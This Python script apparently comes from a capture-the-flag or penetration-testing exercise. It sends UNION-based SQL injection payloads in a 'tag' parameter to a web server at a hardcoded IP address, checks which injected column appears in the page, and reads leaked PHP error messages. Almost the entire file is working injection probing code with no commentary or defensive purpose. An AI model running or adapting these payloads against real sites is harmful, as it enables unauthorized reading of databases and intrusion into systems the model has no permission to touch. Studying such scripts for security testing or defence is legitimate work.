# -*- coding: utf-8 -*-
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def inj(tag):
    r = S.get(BASE + "/", params={"tag": tag}, timeout=25)
    b = r.text
    if "Fatal error" in b:
        m = re.search(r"Uncaught (\w+): (.*?) in /app", b, re.S)
        return "ERR", (" ".join(m.group(0).split())[:200]), b
    return "OK", "len=%d" % len(b), b


print("=== which column renders?")
for tag in [
    "and 1=2 union select 1001,1002,1003,1004,1005,1006-- -",
    "and 1=2 union select 1,'AAA2',3,4,5,6-- -",
    "and 1=2 union select 1,'2',AAA3,4,5,6-- -",
]:
    st, info, b = inj(tag)
    print("%-56r %-4s %s" % (tag, st, info))
    for m in re.finditer(r'<a href="/\?p=([^"]*)">(.*?)</a>', b, re.S):
        print("      p=%r -> %r" % (m.group(1), " ".join(m.group(2).split())[:60]))
